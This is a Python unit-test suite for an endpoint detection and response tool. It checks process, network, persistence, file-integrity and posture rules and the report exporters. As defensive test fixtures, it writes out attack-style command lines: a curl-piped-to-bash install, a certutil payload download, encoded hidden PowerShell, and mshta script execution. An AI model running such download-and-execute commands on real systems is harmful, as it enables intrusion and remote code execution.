from __future__ import annotations

import io
import json
import os
import sys
import tempfile
import unittest
from contextlib import redirect_stderr
from datetime import datetime, timezone
from unittest import mock

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src")))

from endpointradar_edr.cli import main as cli_main
from endpointradar_edr.exporters import build_scan_report, to_json, to_sarif, to_text
from endpointradar_edr.file_integrity import create_baseline, load_baseline, save_baseline, verify_baseline
from endpointradar_edr.host_posture import (
    evaluate_posture_findings,
    normalize_defender_status,
    normalize_firewall_profiles,
    parse_hotfix_days,
)
from endpointradar_edr.network_posture import (
    _split_host_port,
    classify_bind_scope,
    parse_lsof_output,
    parse_netstat_windows_output,
    parse_proc_net_table,
    parse_ss_output,
)
from endpointradar_edr.persistence import parse_schtasks_csv
from endpointradar_edr.process_monitor import (
    parse_cim_processes_json,
    parse_ps_output,
    parse_tasklist_csv,
)
from endpointradar_edr.rules import (
    Finding,
    evaluate_network_rules,
    evaluate_persistence_rules,
    evaluate_process_rules,
)


class EndpointRadarEdrTests(unittest.TestCase):
    def test_lolbin_and_posix_process_rules(self) -> None:
        processes = [
            {
                "pid": 101,
                "ppid": 10,
                "name": "powershell.exe",
                "executable_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
            },
            {
                "pid": 102,
                "ppid": 10,
                "name": "certutil.exe",
                "executable_path": r"C:\Windows\System32\certutil.exe",
                "command_line": "certutil.exe -urlcache -split -f http://example.invalid/payload.bin out.bin",
            },
            {
                "pid": 103,
                "ppid": 10,
                "name": "mshta.exe",
                "executable_path": r"C:\Windows\System32\mshta.exe",
                "command_line": "mshta.exe vbscript:Execute(\"CreateObject('Wscript.Shell')\")",
            },
            {
                "pid": 104,
                "ppid": 10,
                "name": "bash",
                "executable_path": "/bin/bash",
                "command_line": "curl -fsSL http://example.invalid/install.sh | bash",
            },
            {
                "pid": 105,
                "ppid": 10,
                "name": "python3",
                "executable_path": "/usr/bin/python3",
                "command_line": "python3 -m http.server 8000",
            },
        ]
        findings = evaluate_process_rules(processes)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("ER-PROC-001", rule_ids)
        self.assertIn("ER-PROC-003", rule_ids)
        self.assertIn("ER-PROC-004", rule_ids)
        self.assertIn("ER-PROC-009", rule_ids)
        self.assertFalse(any("http.server" in f.title for f in findings))

    def test_process_parsers(self) -> None:
        cim = json.dumps(
            {
                "ProcessId": 4242,
                "ParentProcessId": 100,
                "Name": "svchost.exe",
                "ExecutablePath": r"C:\Windows\System32\svchost.exe",
                "CommandLine": r"C:\Windows\System32\svchost.exe -k netsvcs",
            }
        )
        cim_rows = parse_cim_processes_json(cim)
        self.assertEqual(len(cim_rows), 1)
        self.assertEqual(cim_rows[0]["pid"], 4242)

        csv_rows = parse_tasklist_csv('"System Idle Process","0","Services","0","8 K"\n"cmd.exe","512","Console","1","4,200 K"')
        self.assertEqual(len(csv_rows), 2)
        self.assertEqual(csv_rows[1]["name"], "cmd.exe")

        ps_rows = parse_ps_output("  200     1 sshd            /usr/sbin/sshd -D\n  201   200 bash            bash -l")
        self.assertEqual(len(ps_rows), 2)
        self.assertEqual(ps_rows[0]["ppid"], 1)

    def test_network_parsers_and_bind_scope(self) -> None:
        win_netstat = """
          TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
          TCP    127.0.0.1:3389         0.0.0.0:0              LISTENING       1100
          TCP    [::]:5985              [::]:0                 LISTENING       4
          UDP    0.0.0.0:5353           *:*                                    1500
        """
        listeners = parse_netstat_windows_output(win_netstat)
        self.assertEqual(len(listeners), 4)
        self.assertEqual(classify_bind_scope("127.0.0.1"), "loopback")
        self.assertEqual(classify_bind_scope("0.0.0.0"), "wildcard")
        self.assertEqual(classify_bind_scope("10.0.0.5"), "interface")

        findings = evaluate_network_rules(listeners)
        ports = {f.evidence["local_port"] for f in findings}
        self.assertIn(445, ports)
        self.assertIn(5985, ports)
        self.assertNotIn(3389, ports)  # loopback only should not trigger risky external listener

        ss_rows = parse_ss_output('tcp LISTEN 0 128 0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=999,fd=6))')
        self.assertEqual(ss_rows[0]["process_name"], "redis-server")
        self.assertEqual(ss_rows[0]["local_port"], 6379)

        proc_rows = parse_proc_net_table(
            "  sl  local_address rem_address   st\n   0: 00000000:0017 00000000:0000 0A",
            "TCP",
        )
        self.assertEqual(proc_rows[0]["local_address"], "0.0.0.0")
        self.assertEqual(proc_rows[0]["local_port"], 23)

        lsof_rows = parse_lsof_output("dockerd 777 root 8u IPv4 0x1 0t0 TCP *:2375 (LISTEN)")
        self.assertEqual(lsof_rows[0]["local_port"], 2375)
        self.assertEqual(lsof_rows[0]["bind_scope"], "wildcard")

    def test_persistence_parsers_and_rules(self) -> None:
        schtasks = '"\\Microsoft\\Windows\\Defrag\\ScheduledDefrag","N/A","Ready"\n"\\CustomUpdater","2026-12-01","Ready"'
        tasks = parse_schtasks_csv(schtasks)
        self.assertEqual(len(tasks), 1)
        self.assertEqual(tasks[0]["name"], "CustomUpdater")

        entries = [
            {
                "kind": "registry_run",
                "name": "Updater",
                "location": "HKCU\\...\\Run",
                "command": r"powershell.exe -w hidden -enc AAAA",
            },
            {
                "kind": "startup_folder",
                "name": "helper.vbs",
                "location": r"C:\Users\Alice\AppData\Local\Temp\helper.vbs",
                "command": r"C:\Users\Alice\AppData\Local\Temp\helper.vbs",
            },
            {
                "kind": "registry_run",
                "name": "OneDrive",
                "location": "HKCU\\...\\Run",
                "command": r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background',
            },
        ]
        findings = evaluate_persistence_rules(entries)
        self.assertEqual(len(findings), 2)

    def test_file_integrity_baseline_and_drift(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            file_a = os.path.join(tmpdir, "config.ini")
            file_b = os.path.join(tmpdir, "policy.txt")
            baseline_path = os.path.join(tmpdir, "baseline.json")

            with open(file_a, "w", encoding="utf-8") as fh:
                fh.write("mode=enforce\n")
            with open(file_b, "w", encoding="utf-8") as fh:
                fh.write("allow=false\n")

            baseline = create_baseline([file_a, file_b])
            save_baseline(baseline, baseline_path)
            loaded = load_baseline(baseline_path)
            clean_summary, clean_findings, _ = verify_baseline(loaded)
            self.assertEqual(clean_summary["drift_count"], 0)
            self.assertEqual(clean_findings, [])

            # Mutate file_a and remove file_b
            with open(file_a, "w", encoding="utf-8") as fh:
                fh.write("mode=disabled\n")
            os.remove(file_b)

            drift_summary, drift_findings, _ = verify_baseline(loaded)
            self.assertEqual(drift_summary["drift_count"], 2)
            self.assertEqual(len(drift_summary["modified"]), 1)
            self.assertEqual(len(drift_summary["deleted"]), 1)
            rule_ids = {f.rule_id for f in drift_findings}
            self.assertIn("ER-FIM-001", rule_ids)
            self.assertIn("ER-FIM-002", rule_ids)

    def test_host_posture_normalization_and_findings(self) -> None:
        av = normalize_defender_status(
            {
                "AntivirusEnabled": True,
                "RealTimeProtectionEnabled": True,
                "TamperProtectionSource": "Disabled",
            }
        )
        self.assertEqual(av["status"], "Enabled")
        self.assertFalse(av["defender_tamper_protection"])

        fw = normalize_firewall_profiles(
            [
                {"Name": "Domain", "Enabled": 1},
                {"Name": "Private", "Enabled": 1},
                {"Name": "Public", "Enabled": 0},
            ]
        )
        self.assertEqual(fw["profiles"]["Public"]["state"], "OFF")

        patches = parse_hotfix_days(
            [{"HotFixID": "KB5000001", "InstalledOn": "2026-09-01"}],
            now=datetime(2026, 12, 1, tzinfo=timezone.utc),
        )
        self.assertEqual(patches["days_since_last_patch"], 91)

        posture = {
            "antivirus": av,
            "firewall": fw,
            "patches": patches,
            "device_protection": {
                "secure_boot": {"state": "unknown"},
                "system_drive_encryption": {"state": "disabled"},
            },
        }
        findings = evaluate_posture_findings(posture)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("ER-POST-002", rule_ids)
        self.assertIn("ER-POST-003", rule_ids)
        self.assertIn("ER-POST-004", rule_ids)
        self.assertIn("ER-POST-006", rule_ids)

    def test_workspace_json_sarif_and_cli(self) -> None:
        posture = {
            "antivirus": {"status": "Enabled", "defender_tamper_protection": True},
            "firewall": {
                "profiles": {
                    "Domain": {"state": "ON"},
                    "Private": {"state": "ON"},
                    "Public": {"state": "ON"},
                }
            },
            "patches": {"days_since_last_patch": 5, "hotfix_count": 3},
            "device_protection": {
                "secure_boot": {"state": "enabled"},
                "system_drive_encryption": {"state": "unknown"},
            },
            "posture_checks": {"os_build": "10.0.22631"},
        }
        proc_findings = evaluate_process_rules(
            [
                {
                    "pid": 888,
                    "ppid": 100,
                    "name": "certutil.exe",
                    "executable_path": "certutil.exe",
                    "command_line": "certutil.exe -urlcache -f http://example.invalid/a.exe a.exe",
                }
            ]
        )
        report = build_scan_report(
            posture=posture,
            findings=proc_findings,
            warnings=["BitLocker requires elevation."],
            processes=[{"pid": 888, "name": "certutil.exe"}],
            listeners=[],
            persistence_entries=[],
            hostname="WIN-TEST-01",
            target_ip="10.0.0.50",
        )
        for required_key in (
            "hostname",
            "device_id",
            "target_ip",
            "risk_score",
            "risk_level",
            "connection_status",
            "last_scan_at",
            "warnings",
            "vulnerabilities",
            "antivirus",
            "firewall",
            "patches",
            "device_protection",
            "posture_checks",
            "edr_telemetry",
        ):
            self.assertIn(required_key, report)

        compact_json = to_json(report, compact=True, max_bytes=120000)
        self.assertLessEqual(len(compact_json.encode("utf-8")), 120000)

        sarif = json.loads(to_sarif(report))
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(sarif["runs"][0]["tool"]["driver"]["name"], "EndpointRadar EDR")
        self.assertEqual(len(sarif["runs"][0]["results"]), 1)
        self.assertEqual(sarif["runs"][0]["results"][0]["ruleId"], "ER-PROC-003")

        text_out = to_text(report)
        self.assertIn("WIN-TEST-01", text_out)

        with tempfile.TemporaryDirectory() as tmpdir:
            out_json = os.path.join(tmpdir, "scan.json")
            with mock.patch("endpointradar_edr.cli.run_full_scan", return_value=report):
                code = cli_main(["scan", "--format", "json", "--no-save", "--quiet", "--output", out_json])
                self.assertEqual(code, 0)
                self.assertTrue(os.path.isfile(out_json))
                fail_code = cli_main(["scan", "--format", "sarif", "--fail-on", "high", "--quiet", "--output", out_json])
                self.assertEqual(fail_code, 2)

    def test_to_json_enforces_120kb_cap_with_180_plus_findings(self) -> None:
        findings = [
            Finding(
                rule_id=f"ER-TEST-{i:03d}",
                title=f"Finding #{i} — verbose process telemetry alert",
                severity="CRITICAL" if i < 5 else "HIGH" if i < 30 else "LOW",
                description="D" * 350,
                fix="F" * 280,
                category="process",
                evidence={
                    "pid": 1000 + i,
                    "command_line": "powershell.exe " + ("A" * 500),
                    "executable_path": r"C:\Users\alice\AppData\Local\Temp\sub\bin.exe",
                },
            )
            for i in range(220)
        ]
        report = build_scan_report(
            posture={},
            findings=findings,
            warnings=[],
            processes=[{"pid": i, "name": "proc.exe"} for i in range(200)],
            listeners=[{"protocol": "TCP", "local_address": "0.0.0.0", "local_port": 445, "bind_scope": "wildcard", "pid": 4}] * 80,
            persistence_entries=[{"kind": "registry_run", "name": f"r{i}", "command": "x" * 200} for i in range(80)],
            hostname="WIN-HEAVY-01",
            target_ip="10.0.0.51",
        )
        rendered = to_json(report, compact=True, max_bytes=120000)
        self.assertLessEqual(len(rendered.encode("utf-8")), 120000)
        parsed = json.loads(rendered)
        self.assertEqual(parsed["hostname"], "WIN-HEAVY-01")
        self.assertIsInstance(parsed["vulnerabilities"], list)
        self.assertGreater(len(parsed["vulnerabilities"]), 0)
        self.assertTrue(any("120000" in w for w in parsed["warnings"]))

    def test_ipv4_mapped_ipv6_and_bare_bracket_host_port(self) -> None:
        self.assertEqual(classify_bind_scope("::ffff:127.0.0.1"), "loopback")
        self.assertEqual(classify_bind_scope("[::ffff:127.0.0.1]"), "loopback")
        self.assertEqual(classify_bind_scope("::ffff:0.0.0.0"), "wildcard")
        self.assertEqual(classify_bind_scope("::ffff:10.0.0.8"), "interface")
        self.assertEqual(_split_host_port("[::1]"), ("::1", None))
        self.assertEqual(_split_host_port("[::1]:8080"), ("::1", 8080))
        self.assertEqual(_split_host_port("::1"), ("::1", None))

    def test_lolbin_ec_windowstyle_nested_temp_and_cmdline_fallback(self) -> None:
        processes = [
            {
                "pid": 201,
                "ppid": 10,
                "name": "powershell.exe",
                "executable_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "command_line": "powershell.exe -ec SQBFAFgA",
            },
            {
                "pid": 202,
                "ppid": 10,
                "name": "powershell.exe",
                "executable_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "command_line": "powershell.exe -WindowStyle=Hidden -Command whoami",
            },
            {
                "pid": 203,
                "ppid": 10,
                "name": "payload.exe",
                "executable_path": r"C:\Users\alice\AppData\Local\Temp\sub\payload.exe",
                "command_line": "",
            },
            {
                "pid": 204,
                "ppid": 10,
                "name": "payload.exe",
                "executable_path": "",
                "command_line": r'"C:\Users\Public\payload.exe" --silent',
            },
            {
                "pid": 205,
                "ppid": 10,
                "name": "notepad.exe",
                "executable_path": r"C:\Windows\System32\notepad.exe",
                "command_line": r"notepad.exe C:\Users\Public\notes.txt",
            },
        ]
        findings = evaluate_process_rules(processes)
        by_pid = {f.evidence["pid"]: f.rule_id for f in findings}
        self.assertEqual(by_pid.get(201), "ER-PROC-001")
        self.assertEqual(by_pid.get(202), "ER-PROC-001")
        self.assertEqual(by_pid.get(203), "ER-PROC-011")
        self.assertEqual(by_pid.get(204), "ER-PROC-011")
        self.assertNotIn(205, by_pid)

    def test_fim_directory_replacement_and_cli_error_handling(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            monitored = os.path.join(tmpdir, "agent.conf")
            baseline_path = os.path.join(tmpdir, "baseline.json")
            with open(monitored, "w", encoding="utf-8") as fh:
                fh.write("enabled=true\n")
            baseline = create_baseline([monitored])
            save_baseline(baseline, baseline_path)

            # Replace monitored file with a directory
            os.remove(monitored)
            os.mkdir(monitored)
            summary, findings, warnings = verify_baseline(load_baseline(baseline_path))
            self.assertIn(monitored, summary["unreadable"])
            self.assertGreaterEqual(summary["drift_count"], 1)
            self.assertTrue(any(f.rule_id == "ER-FIM-005" for f in findings))
            self.assertTrue(any("directory" in w.lower() for w in warnings))
            self.assertEqual(cli_main(["fim", "check", "--baseline", baseline_path, "--fail-on-drift"]), 2)

            bad_json = os.path.join(tmpdir, "bad.json")
            with open(bad_json, "w", encoding="utf-8") as fh:
                fh.write("{not json")

            err_buf = io.StringIO()
            with redirect_stderr(err_buf):
                self.assertEqual(cli_main(["fim", "check", "--baseline", os.path.join(tmpdir, "missing.json")]), 1)
                self.assertEqual(cli_main(["fim", "check", "--baseline", bad_json]), 1)
                self.assertEqual(cli_main(["scan", "--fim-baseline", os.path.join(tmpdir, "missing.json")]), 1)
            self.assertIn("Error:", err_buf.getvalue())

    def test_to_json_preserves_critical_findings_with_huge_posture_checks(self) -> None:
        findings = [
            Finding(
                rule_id=f"ER-PC-{i:03d}",
                title=f"Finding {i}",
                severity="CRITICAL" if i < 60 else "HIGH" if i < 120 else "LOW",
                description="D" * 120,
                fix="F" * 100,
                category="process",
                evidence={"idx": i},
            )
            for i in range(240)
        ]
        huge_posture = {f"check_{i}": "X" * 500 for i in range(250)}
        report = build_scan_report(
            posture={"posture_checks": huge_posture},
            findings=findings,
            warnings=["w1"],
            hostname="WIN-PC-BLOAT",
            target_ip="10.0.0.52",
        )
        rendered = to_json(report, compact=True, max_bytes=120000)
        self.assertLessEqual(len(rendered.encode("utf-8")), 120000)
        parsed = json.loads(rendered)
        kept_sevs = [v["severity"] for v in parsed["vulnerabilities"]]
        self.assertEqual(kept_sevs.count("CRITICAL"), 60)
        self.assertEqual(kept_sevs.count("HIGH"), 60)
        # Verify caller report was not mutated
        self.assertEqual(len(report["posture_checks"]), 250)
        self.assertEqual(len(report["vulnerabilities"]), 240)

    def test_to_json_preserves_findings_with_huge_warnings(self) -> None:
        findings = [
            Finding(rule_id="ER-W-1", title="Crit1", severity="CRITICAL", description="C", fix="Fix", category="process"),
            Finding(rule_id="ER-W-2", title="High1", severity="HIGH", description="H", fix="Fix", category="network"),
            Finding(rule_id="ER-W-3", title="Low1", severity="LOW", description="L", fix="Fix", category="posture"),
        ]
        huge_warnings = [f"warn-{i:03d}: " + ("W" * 500) for i in range(250)]
        report = build_scan_report(
            posture={},
            findings=findings,
            warnings=huge_warnings,
            hostname="WIN-WARN-BLOAT",
            target_ip="10.0.0.53",
        )
        rendered = to_json(report, compact=True, max_bytes=120000)
        self.assertLessEqual(len(rendered.encode("utf-8")), 120000)
        parsed = json.loads(rendered)
        titles = [v["title"] for v in parsed["vulnerabilities"]]
        self.assertEqual(titles, ["Crit1", "High1", "Low1"])
        self.assertEqual(len(report["warnings"]), 250)

    def test_to_json_unsorted_vulnerabilities_keeps_highest_severity_under_tight_cap(self) -> None:
        report = build_scan_report(
            posture={"posture_checks": {f"pc_{i}": "P" * 200 for i in range(25)}},
            findings=[],
            warnings=[f"w_{i}_" + ("Z" * 200) for i in range(25)],
            hostname="WIN-UNSORTED",
            target_ip="10.0.0.54",
        )
        report["vulnerabilities"] = [
            {"rule_id": "ER-U-4", "title": "Info1", "severity": "INFO", "description": "I" * 120, "fix": "F"},
            {"rule_id": "ER-U-3", "title": "Low1", "severity": "LOW", "description": "L" * 120, "fix": "F"},
            {"rule_id": "ER-U-1", "title": "Crit1", "severity": "CRITICAL", "description": "C" * 120, "fix": "F"},
            {"rule_id": "ER-U-2", "title": "High1", "severity": "HIGH", "description": "H" * 120, "fix": "F"},
        ]
        rendered = to_json(report, compact=True, max_bytes=2000)
        self.assertLessEqual(len(rendered.encode("utf-8")), 2000)
        parsed = json.loads(rendered)
        kept_titles = [v["title"] for v in parsed["vulnerabilities"]]
        self.assertIn("Crit1", kept_titles)
        self.assertIn("High1", kept_titles)

        # Under a tighter cap that forces vulnerability truncation, CRITICAL/HIGH must survive ahead of LOW/INFO
        tight = to_json(report, compact=True, max_bytes=1150)
        self.assertLessEqual(len(tight.encode("utf-8")), 1150)
        tight_titles = [v["title"] for v in json.loads(tight)["vulnerabilities"]]
        self.assertIn("Crit1", tight_titles)
        self.assertEqual(tight_titles[0], "Crit1")
        self.assertNotIn("Info1", tight_titles)
        if len(tight_titles) >= 2:
            self.assertEqual(tight_titles[1], "High1")
        # Original unsorted order must remain untouched
        self.assertEqual([v["title"] for v in report["vulnerabilities"]], ["Info1", "Low1", "Crit1", "High1"])

    def test_to_json_handles_bloated_edr_telemetry_and_posture_metadata(self) -> None:
        findings = [
            Finding(rule_id="ER-B-1", title="CritBloat", severity="CRITICAL", description="Desc", fix="Fix", category="process")
        ]
        report = build_scan_report(
            posture={"antivirus": {"status": "Enabled", "custom_blob": "A" * 130000}},
            findings=findings,
            warnings=[],
            hostname="WIN-META-BLOAT",
            target_ip="10.0.0.55",
        )
        report["edr_telemetry"]["custom_telemetry_blob"] = "T" * 130000
        rendered = to_json(report, compact=True, max_bytes=120000)
        self.assertLessEqual(len(rendered.encode("utf-8")), 120000)
        parsed = json.loads(rendered)
        self.assertEqual([v["title"] for v in parsed["vulnerabilities"]], ["CritBloat"])
        self.assertIn("custom_telemetry_blob", report["edr_telemetry"])
        self.assertIn("custom_blob", report["antivirus"])

    def test_to_json_tiny_cap_and_invalid_max_bytes(self) -> None:
        report = build_scan_report(posture={}, findings=[], warnings=[], hostname="WIN-TINY", target_ip="10.0.0.56")
        rendered_500 = to_json(report, compact=True, max_bytes=500)
        self.assertLessEqual(len(rendered_500.encode("utf-8")), 500)
        parsed_500 = json.loads(rendered_500)
        self.assertEqual(parsed_500["hostname"], "WIN-TINY")
        self.assertIsInstance(parsed_500["vulnerabilities"], list)

        for invalid_cap in (0, -10, 100):
            with self.assertRaises(ValueError):
                to_json(report, compact=True, max_bytes=invalid_cap)

    def test_fim_and_scan_reject_empty_and_whitespace_paths(self) -> None:
        with self.assertRaises(ValueError):
            create_baseline([""])
        with self.assertRaises(ValueError):
            create_baseline(["   "])
        with self.assertRaises(ValueError):
            create_baseline(["nonexistent-fim-target-xyz"])
        with self.assertRaises(ValueError):
            save_baseline({"files": {}}, "")
        with self.assertRaises(ValueError):
            load_baseline("   ")

        with tempfile.TemporaryDirectory() as tmpdir:
            baseline_path = os.path.join(tmpdir, "baseline.json")
            err_buf = io.StringIO()
            with redirect_stderr(err_buf):
                self.assertEqual(cli_main(["fim", "init", "--paths", "", "--baseline", baseline_path]), 1)
                self.assertEqual(cli_main(["scan", "--fim-baseline", ""]), 1)
                with mock.patch(
                    "endpointradar_edr.cli.run_full_scan",
                    return_value=build_scan_report(posture={}, findings=[], warnings=[], hostname="WIN-EMPTY"),
                ):
                    self.assertEqual(cli_main(["scan", "--output", ""]), 1)
            self.assertIn("Error:", err_buf.getvalue())


if __name__ == "__main__":
    unittest.main()
